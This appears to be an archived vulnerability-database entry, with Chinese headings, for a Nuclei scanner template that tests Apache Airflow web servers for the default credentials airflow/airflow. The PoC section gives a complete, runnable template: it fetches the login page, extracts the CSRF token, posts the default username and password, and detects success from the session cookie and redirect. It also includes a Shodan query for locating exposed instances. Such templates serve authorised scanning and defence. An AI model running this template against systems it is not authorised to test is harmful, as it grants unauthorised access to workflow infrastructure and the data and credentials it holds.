---
title: 'airflow-default-login: Apache Airflow Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Airflow
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/airflow-default-login.yaml
biupoc_url: https://poc.biu.life/ti/r1EIB1_JhB97S0MdesaquJfG-YZHl6kQyNRUseeIxBg64OMh4xJ0Ar0GTjZ1dDI6Lra0Ii-w7Mw4LUou0JA5Zg
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/airflow-default-credentials.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/airflow-default-login.yaml
- https://www.acunetix.com/vulnerabilities/web/apache-airflow-default-credentials/
- https://docs.escape.tech/documentation/reference/vulnerabilities/airflow_default_login/
- https://cloud.projectdiscovery.io/public/airflow-default-login
- https://stack.chaitin.com/poc/detail/17
- https://airflow.apache.org/docs/apache-airflow/2.6.1/security/webserver.html
- https://stackoverflow.com/questions/66160780/first-time-login-to-apache-airflow-asks-for-username-and-password-what-is-the-u
- https://airflow.apache.org/docs/apache-airflow/stable/core-concepts/auth-manager/simple/index.html
- https://www.reddit.com/r/apache_airflow/comments/1ndxjl6/airflow_in_docker_container_default_user_name/
---

# airflow-default-login: Apache Airflow Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/r1EIB1_JhB97S0MdesaquJfG-YZHl6kQyNRUseeIxBg64OMh4xJ0Ar0GTjZ1dDI6Lra0Ii-w7Mw4LUou0JA5Zg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Airflow
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Airflow default login credentials were discovered.

## PoC

```yaml
id: airflow-default-login

info:
  name: Apache Airflow Default Login
  author: pdteam
  severity: high
  description: Apache Airflow default login credentials were discovered.
  reference:
    - https://airflow.apache.org/docs/apache-airflow/stable/start/docker.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    product: airflow
    vendor: apache
    max-request: 2
    shodan-query: title:"Sign In - Airflow"
  tags: airflow,default-login,apache,vuln

http:
  - raw:
      - |
        GET /login/ HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
      - |
        POST /login/ HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}/admin/airflow/login

        username={{username}}&password={{password}}&_csrf_token={{csrf_token}}

    attack: pitchfork
    payloads:
      username:
        - airflow
      password:
        - airflow

    extractors:
      - type: regex
        name: csrf_token
        group: 1
        internal: true
        regex:
          - 'type="hidden" value="(.*?)">'

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'contains(body_1, "Sign In - Airflow")'
          - 'contains(header_2, "session=.")'
          - 'status_code_2 == 302'
        condition: and

      - type: word
        words:
          - 'You should be redirected automatically to target URL: <a href="/">'
# digest: 4a0a00473045022100f781b3ac929b8185fcb7e05c25146a021b76396fa30133bad9a44ac36c459b6002201e47fcf4299271dfbdfe71d7439899b5e0aad5d9bdee23fbab8f0fd73229035f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_airflow-default-login-apache-airflow-default-login.yaml`](../../pocs/2025/2025_airflow-default-login-apache-airflow-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/airflow-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/airflow-default-credentials.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/airflow-default-login.yaml
- https://www.acunetix.com/vulnerabilities/web/apache-airflow-default-credentials/
- https://docs.escape.tech/documentation/reference/vulnerabilities/airflow_default_login/
- https://cloud.projectdiscovery.io/public/airflow-default-login
- https://stack.chaitin.com/poc/detail/17
- https://airflow.apache.org/docs/apache-airflow/2.6.1/security/webserver.html
- https://stackoverflow.com/questions/66160780/first-time-login-to-apache-airflow-asks-for-username-and-password-what-is-the-u
- https://airflow.apache.org/docs/apache-airflow/stable/core-concepts/auth-manager/simple/index.html
- https://www.reddit.com/r/apache_airflow/comments/1ndxjl6/airflow_in_docker_container_default_user_name/
